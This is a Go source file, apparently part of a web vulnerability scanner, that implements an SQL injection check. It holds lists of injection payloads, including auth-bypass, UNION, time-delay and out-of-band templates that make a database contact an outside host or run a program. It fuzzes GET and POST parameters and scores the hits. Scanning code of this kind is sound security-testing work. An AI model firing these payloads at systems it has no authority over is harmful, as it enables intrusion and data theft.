package checks

import (
	"bytes"
	"context"
	"fmt"
	"net/http"
	"net/url"
	"strings"
	"time"

	"github.com/Zer0Daemon/tachyon/internal/engine"
	"github.com/Zer0Daemon/tachyon/internal/httpx"
	"github.com/Zer0Daemon/tachyon/internal/oob"
	"github.com/Zer0Daemon/tachyon/types"
)

type SQLInjection struct{}

func NewSQLInjection() *SQLInjection { return &SQLInjection{} }

func (s *SQLInjection) ID() string          { return "S-001" }
func (s *SQLInjection) Name() string        { return "SQLi Scanner" }
func (s *SQLInjection) Description() string { return "Fuzzes parameters and request bodies for SQL injection" }

// sqliPayloads is an expanded set covering error-based, boolean-based,
// UNION probes, auth-bypass classics, and DB-specific patterns.
var sqliPayloads = []string{
	// --- Error-based: quote / quote-comment triggers ---
	"'",
	"''",
	"';--",
	"'#",
	"\" --",
	");--",
	"'||'1'='1",

	// --- Boolean-based ---
	"' OR '1'='1",
	"' OR 1=1--",
	"' OR 1=1#",
	"\" OR \"1\"=\"1",
	"') OR ('1'='1",
	"' OR 'x'='x",
	"1 OR 1=1",
	"' AND 1=1--",
	"' AND 1=2--",

	// --- Auth-bypass classics ---
	"admin'--",
	"' OR 1=1 LIMIT 1--",
	"') OR '1'='1'--",
	"\" OR 1=1 --",
	"') OR 1=1 --",

	// --- UNION structure probes ---
	"' UNION SELECT NULL--",
	"' UNION SELECT NULL,NULL--",
	"' UNION SELECT NULL,NULL,NULL--",

	// --- DB-specific ---
	"'||CHR(113)||'",           // Oracle character injection
	"' AND SLEEP(0)--",         // MySQL zero-sleep (tests parser without delay)
	"'; SELECT pg_sleep(0)--",  // Postgres zero-sleep
	"' AND 1=CONVERT(int,'a')--", // MSSQL type-error probe
}

func (s *SQLInjection) Run(ctx context.Context, client *httpx.Client, ep engine.Endpoint) ([]types.Finding, []engine.Endpoint, error) {
	base, err := url.Parse(ep.URL)
	if err != nil {
		return nil, nil, nil
	}

	params := ExtractParams(base)
	names := make([]string, 0, len(params))
	for _, p := range params {
		names = append(names, p.Name)
	}

	// Fire DB-level OOB probes. MySQL LOAD_FILE, Postgres COPY PROGRAM,
	// and MSSQL xp_cmdshell/xp_dirtree can all generate out-of-band
	// interactions when the injection point reaches a sufficiently
	// privileged query.
	s.fireOOB(ctx, client, base, names)

	// ----------------------------------------------------------------
	// Baseline request for differential analysis.
	// ----------------------------------------------------------------
	baseStart := time.Now()
	baseResp, _ := client.Get(ctx, ep.URL)
	baseRTT := time.Since(baseStart)
	baseLen, baseCode := 0, 0
	if baseResp != nil {
		baseLen = len(baseResp.Body)
		baseCode = baseResp.StatusCode
	}

	// ----------------------------------------------------------------
	// Phase A: GET parameter fuzzing.
	// ----------------------------------------------------------------
	for _, p := range params {
		for _, payload := range sqliPayloads {
			u := *base
			q := u.Query()
			q.Set(p.Name, payload)
			q.Set("_tachyon", randomHex(6))
			u.RawQuery = q.Encode()

			start := time.Now()
			rsp, err := client.Get(ctx, u.String())
			rtt := time.Since(start)
			if err != nil {
				continue
			}

			sig := isSQLInjectionVulnerable(rsp)
			diff := differentialSignal(baseCode, baseLen, baseRTT, rsp.StatusCode, len(rsp.Body), rtt)
			if sig || diff.strong {
				return []types.Finding{s.buildFinding(ctx, client, ep.URL, u.String(), p, payload, "GET", rsp, baseCode, baseLen, baseRTT, rtt, sig, diff)}, nil, nil
			}
		}
	}

	// ----------------------------------------------------------------
	// Phase B: POST body fuzzing — form-encoded and JSON.
	// ----------------------------------------------------------------
	for _, p := range params {
		for _, payload := range sqliPayloads {
			for _, bodyType := range []string{"form", "json"} {
				if f := s.tryPostPayload(ctx, client, base.String(), p.Name, payload, bodyType); f != nil {
					return []types.Finding{*f}, nil, nil
				}
			}
		}
	}

	return nil, nil, nil
}

// sqliOOBTemplates are DB-specific payloads whose side effect is an
// outbound network lookup — MySQL LOAD_FILE on a UNC path, MSSQL
// xp_dirtree, Postgres COPY PROGRAM, and Oracle UTL_HTTP.
var sqliOOBTemplates = []string{
	// MSSQL xp_dirtree over SMB
	`';EXEC master..xp_dirtree '\\%s\a'--`,
	// MySQL LOAD_FILE with DNS-resolvable UNC
	`' UNION SELECT LOAD_FILE(CONCAT('\\\\\\\\','%s','\\\\a'))--`,
	// Postgres COPY PROGRAM (needs superuser, but worth trying)
	`'; COPY (SELECT '') TO PROGRAM 'nslookup %s'--`,
	// Oracle UTL_HTTP.REQUEST
	`' OR UTL_HTTP.REQUEST('http://%s')=''--`,
	// Generic in-band SELECT that some ORMs will expand
	`' OR 1=(SELECT LOAD_FILE(CONCAT('\\\\','%s','\\a')))--`,
}

func (s *SQLInjection) fireOOB(ctx context.Context, client *httpx.Client, base *url.URL, params []string) {
	provider := client.OOB()
	if provider == nil || !provider.Enabled() {
		return
	}
	for _, param := range params {
		for _, tmpl := range sqliOOBTemplates {
			if ctx.Err() != nil {
				return
			}
			payload, ok := oob.MintFor(provider, oob.Context{
				CheckID: "S-001",
				URL:     base.String(),
				Method:  http.MethodGet,
				Param:   param,
			})
			if !ok {
				return
			}
			injected := fmt.Sprintf(tmpl, payload.Domain)
			u := *base
			q := u.Query()
			q.Set(param, injected)
			q.Set("_tachyon", randomHex(6))
			u.RawQuery = q.Encode()
			_, _ = client.Get(ctx, u.String())
		}
	}
}

// tryPostPayload sends a single POST request with the payload in the body (form or JSON).
func (s *SQLInjection) tryPostPayload(ctx context.Context, client *httpx.Client, targetURL, param, payload, bodyType string) *types.Finding {
	var body string
	var ct string

	switch bodyType {
	case "json":
		body = fmt.Sprintf(`{"%s":%q}`, param, payload)
		ct = "application/json"
	default:
		body = url.Values{param: {payload}}.Encode()
		ct = "application/x-www-form-urlencoded"
	}

	req, err := http.NewRequest(http.MethodPost, targetURL, bytes.NewBufferString(body))
	if err != nil {
		return nil
	}
	req.Header.Set("Content-Type", ct)

	rsp, err := client.Do(ctx, req)
	if err != nil || !isSQLInjectionVulnerable(rsp) {
		return nil
	}

	snippet := firstMatchSnippet(strings.ToLower(string(rsp.Body)), 200)
	return &types.Finding{
		VulnerabilityID: "S-001",
		Severity:        "CRITICAL",
		Description:     fmt.Sprintf("SQLi suspected at %s via POST %s body (Param: %s)", targetURL, bodyType, param),
		Remediation:     "Use parameterised queries/prepared statements and validate all input.",
		Request:         types.ScanRequest{URL: targetURL, Method: http.MethodPost},
		HTTPResponse:    rsp.Body,
		Verification:    types.Verification{Status: "suspected", Confidence: 0.80, Method: "post-body+error-signature"},
		Evidence: []types.Evidence{{
			URL:        targetURL,
			StatusCode: rsp.StatusCode,
			Snippet:    snippet,
			Notes:      fmt.Sprintf("method=POST param=%s body_type=%s inj_code=%d inj_len=%d", param, bodyType, rsp.StatusCode, len(rsp.Body)),
		}},
	}
}

// buildFinding constructs a fully verified finding from a GET injection hit.
func (s *SQLInjection) buildFinding(
	ctx context.Context, client *httpx.Client,
	epURL, injURL string, p Param, payload, method string,
	rsp *httpx.Response,
	baseCode, baseLen int, baseRTT, rtt time.Duration,
	sig bool, diff diffInfo,
) types.Finding {
	param := p.Name
	status := "suspected"
	conf := 0.78
	m := "error-signature"
	if !sig && diff.strong {
		m = "differential"
	}
	if sig && diff.strong {
		conf = 0.90
		m = "error-signature+differential"
	} else if diff.moderate {
		conf = 0.85
		m = m + "+differential"
	}

	base, _ := url.Parse(epURL)

	stable := s.stabilityConfirm(ctx, client, injURL)
	if stable {
		conf = maxf(conf, 0.90)
		m = m + "+stable"
	}

	directional := s.directionalConfirm(ctx, client, *base, p, payload)
	if directional {
		conf = maxf(conf, 0.92)
		m = m + "+directional"
	}

	timeVerified := false
	if deadline, ok := ctx.Deadline(); ok && time.Until(deadline) > 8*time.Second {
		if s.timeBasedConfirm(ctx, client, *base, p) {
			timeVerified = true
			status = "verified"
			conf = 0.95
			m = m + "+time-based"
		}
	}

	if status != "verified" && stable && directional && (sig || diff.strong) {
		status = "verified"
		conf = maxf(conf, 0.94)
		m = m + "+verified"
	}

	u, _ := url.Parse(injURL)
	reqURL := injURL
	if u != nil {
		reqURL = u.String()
	}

	return types.Finding{
		VulnerabilityID: "S-001",
		Severity:        "CRITICAL",
		Description:     fmt.Sprintf("SQLi %s at %s (Param: %s)", status, epURL, param),
		Remediation:     "Use parameterised queries/prepared statements and validate all input.",
		Request:         types.ScanRequest{URL: reqURL, Method: method},
		HTTPResponse:    rsp.Body,
		Verification:    types.Verification{Status: status, Confidence: conf, Method: m},
		Evidence: []types.Evidence{{
			URL:        reqURL,
			StatusCode: rsp.StatusCode,
			Snippet:    firstMatchSnippet(strings.ToLower(string(rsp.Body)), 200),
			Notes: fmt.Sprintf(
				"param=%s base_code=%d base_len=%d base_rtt=%s inj_code=%d inj_len=%d inj_rtt=%s stable=%t directional=%t time_based=%t",
				param, baseCode, baseLen, baseRTT, rsp.StatusCode, len(rsp.Body), rtt, stable, directional, timeVerified,
			),
		}},
	}
}

// ---------------------------------------------------------------------------
// Confirmation helpers
// ---------------------------------------------------------------------------

type diffInfo struct {
	moderate bool
	strong   bool
}

func differentialSignal(baseCode, baseLen int, baseRTT time.Duration, injCode, injLen int, injRTT time.Duration) diffInfo {
	if baseCode != 0 && injCode != baseCode {
		return diffInfo{moderate: true, strong: true}
	}
	if baseLen > 0 {
		delta := float64(abs(injLen-baseLen)) / float64(baseLen)
		if delta > 0.35 {
			return diffInfo{moderate: true, strong: true}
		}
		if delta > 0.20 {
			return diffInfo{moderate: true}
		}
	}
	if baseRTT > 0 && injRTT > baseRTT+800*time.Millisecond {
		return diffInfo{moderate: true}
	}
	return diffInfo{}
}

func (s *SQLInjection) stabilityConfirm(ctx context.Context, client *httpx.Client, injectedURL string) bool {
	r1, err1 := client.Get(ctx, injectedURL)
	if err1 != nil || r1 == nil {
		return false
	}
	r2, err2 := client.Get(ctx, injectedURL)
	if err2 != nil || r2 == nil {
		return false
	}
	if r1.StatusCode != r2.StatusCode {
		return false
	}
	if isSQLInjectionVulnerable(r1) && isSQLInjectionVulnerable(r2) {
		return true
	}
	l1, l2 := len(r1.Body), len(r2.Body)
	if l1 == 0 || l2 == 0 {
		return false
	}
	return float64(abs(l2-l1))/float64(l1) < 0.10
}

func (s *SQLInjection) directionalConfirm(ctx context.Context, client *httpx.Client, base url.URL, p Param, payload string) bool {
	benignU := base
	qb := benignU.Query()
	qb.Set(p.Name, BaselineValue(p))
	qb.Set("_tachyon", randomHex(6))
	benignU.RawQuery = qb.Encode()

	benignStart := time.Now()
	benignRsp, err := client.Get(ctx, benignU.String())
	benignRTT := time.Since(benignStart)
	if err != nil || benignRsp == nil {
		return false
	}

	injU := base
	qi := injU.Query()
	qi.Set(p.Name, payload)
	qi.Set("_tachyon", randomHex(6))
	injU.RawQuery = qi.Encode()

	injStart := time.Now()
	injRsp, err := client.Get(ctx, injU.String())
	injRTT := time.Since(injStart)
	if err != nil || injRsp == nil {
		return false
	}

	if !isSQLInjectionVulnerable(benignRsp) && isSQLInjectionVulnerable(injRsp) {
		return true
	}
	return differentialSignal(benignRsp.StatusCode, len(benignRsp.Body), benignRTT, injRsp.StatusCode, len(injRsp.Body), injRTT).strong
}

func (s *SQLInjection) timeBasedConfirm(ctx context.Context, client *httpx.Client, base url.URL, p Param) bool {
	sleepPayloads := []string{
		"'||(SELECT pg_sleep(2))||'",
		"';WAITFOR DELAY '0:0:2'--",
		"' OR SLEEP(2)--",
	}

	bu := base
	qb := bu.Query()
	qb.Set(p.Name, BaselineValue(p))
	qb.Set("_tachyon", randomHex(6))
	bu.RawQuery = qb.Encode()
	b0 := time.Now()
	if _, err := client.Get(ctx, bu.String()); err != nil {
		return false
	}
	baseRTT := time.Since(b0)

	for _, payload := range sleepPayloads {
		u := base
		q := u.Query()
		q.Set(p.Name, payload)
		q.Set("_tachyon", randomHex(6))
		u.RawQuery = q.Encode()
		t0 := time.Now()
		if _, err := client.Get(ctx, u.String()); err != nil {
			continue
		}
		if time.Since(t0) > baseRTT+1500*time.Millisecond {
			return true
		}
	}
	return false
}

// ---------------------------------------------------------------------------
// Detection helpers
// ---------------------------------------------------------------------------

func isSQLInjectionVulnerable(rsp *httpx.Response) bool {
	if rsp == nil || len(rsp.Body) == 0 {
		return false
	}
	bodyStr := strings.ToLower(string(rsp.Body))

	errorSignatures := []string{
		"sql syntax",
		"syntax error",
		"mysql_fetch",
		"you have an error in your sql syntax",
		"warning: mysql",
		"unclosed quotation mark",
		"quoted string not properly terminated",
		"ora-01756",
		"ora-00933",
		"ora-00907",
		"odbc sql server driver",
		"microsoft ole db provider for sql server",
		"[microsoft][odbc sql server driver]",
		"postgresql query",
		"pg_query()",
		"psql:",
		"dynamic sql error",
		"sqlite_error",
		"sqlite3::sqlexception",
		"sequelizedatabaseerror",
		"sequelize database error",
		"er_parse_error",
		"queryfailederror",
		"pdo::exec",
		"pdo::prepare",
		"invalid query",
		"mysql server version for the right syntax",
		"supplied argument is not a valid mysql",
		"column count doesn't match",
		"operand should contain",
		"unknown column",
		"table doesn't exist",
	}

	if rsp.StatusCode >= 500 {
		for _, k := range []string{"sequelize", "sqlite", "postgres", "mysql", "odbc", "sql", "database"} {
			if strings.Contains(bodyStr, k) {
				return true
			}
		}
	}

	for _, e := range errorSignatures {
		if strings.Contains(bodyStr, e) {
			return true
		}
	}
	return false
}

func maxf(a, b float64) float64 {
	if a > b {
		return a
	}
	return b
}

func abs(x int) int {
	if x < 0 {
		return -x
	}
	return x
}

func firstMatchSnippet(body string, max int) string {
	if max <= 0 {
		max = 200
	}
	if len(body) > max {
		return body[:max]
	}
	return body
}
